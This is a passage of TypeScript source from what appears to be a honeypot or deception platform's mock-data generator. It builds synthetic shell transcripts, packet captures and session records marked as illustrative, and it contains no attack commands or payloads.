        (event.rshoney as S.Rshoney).command = {
          sequence: seq,
          synthetic: step.fidelity === 'synthetic',
          interface: 'shell',
        };
        const prompt = 'root@srv01:~# ';
        if (!terminalStarted) {
          terminalStarted = true;
          frame(
            utf8(`illustrative mock shell\r\n${prompt}`),
            'terminal',
            'server_to_client',
            at - 500,
            txn,
          );
        }
        frame(utf8(`${step.command}\r\n`), 'terminal', 'client_to_server', at, txn);
        const out = step.output ? `${step.output.replace(/\n/g, '\r\n')}\r\n` : '';
        frame(utf8(`${out}${prompt}`), 'terminal', 'server_to_client', at + 120, txn);
      }
      transactions.push(record);
    });

    const capture = row.summary.capture_sha256 ?? null;
    if (capture)
      links.unshift({
        kind: 'capture',
        sha256: capture,
        href: `/api/v1/objects/${capture}`,
        transaction: null,
      });
    const pcap = capture
      ? buildPcap(
          { ip: d.sourceIp, port: plan.sourcePort },
          { ip: d.decoy.ip, port: plan.port },
          segments,
        )
      : null;
    const LIMIT = 500;
    const detail: S.SessionDetail = {
      ...row.summary,
      transactions: transactions.slice(0, LIMIT),
      transactions_truncated: transactions.length > LIMIT,
      links,
    };
    return { material: { detail, frames }, pcap };
  }

  const hostileSessionIds = drafts.filter((d) => d.hostile).map((d) => d.id);
  const shared = buildSharedRecords({
    seed,
    now,
    decoys,
    sessions,
    hostileSessionIds,
    tokenTrips,
    hostOf: (id) => decoys.find((d) => d.id === id)?.host ?? 'a decoy',
  });
  const personaById = new Map(shared.personas.map((p) => [p.id, p]));

  return {
    seed,
    now,
    sensors,
    decoys,
    actors,
    sessions,
    hostileSessionIds,
    tokenTrips,
    novelty,
    firstSeen,
    ...shared,
    session: (id) => byId.get(id),
    persona: (id) => personaById.get(id),
    decoy: (id) => decoys.find((d) => d.id === id),
    actor: (id) => actors.find((a) => a.id === id),
    material(id) {
      const hit = cache.get(id);
      if (hit) return hit;
      const built = build(id);
      if (!built) return undefined;
      if (cache.size > 64) cache.delete(cache.keys().next().value as string);
      cache.set(id, built.material);
      return built.material;
    },
    pcapOwner: (sha256) => pcapOwner.get(sha256),
    recording(sha256) {
      const cached = recordings.get(sha256);
      if (cached) return cached;
      const sealed = captureOwner.get(sha256);
      if (sealed)
        return utf8(
          JSON.stringify({
            format: 'rsh-recording/1',
            session_id: sealed,
            artifacts: [{ name: 'wire.pcapng', sha256: pcapDigestOf(sha256) }],
            illustrative: true,
          }),
        );
      const owner = pcapOwner.get(sha256);
      if (!owner) return undefined;
      const pcap = build(owner)?.pcap ?? undefined;
      if (pcap) {
        if (recordings.size > 16) recordings.delete(recordings.keys().next().value as string);
        recordings.set(sha256, pcap);
      }
      return pcap;
    },
  };
}

/** Product name of a profile reference (`name@version` → `name`), as the overview groups it. */
export function productOfProfile(profile: string | null | undefined): string {
  return (profile ?? '').split('@')[0] || 'unknown';
}

/** Assets of the organisation matching a vulnerability (exposure correlation, illustrative). */
export function exposureAssets(vuln: string): number {
  return EXPOSURE_ASSETS[vuln]?.length ?? 0;
}
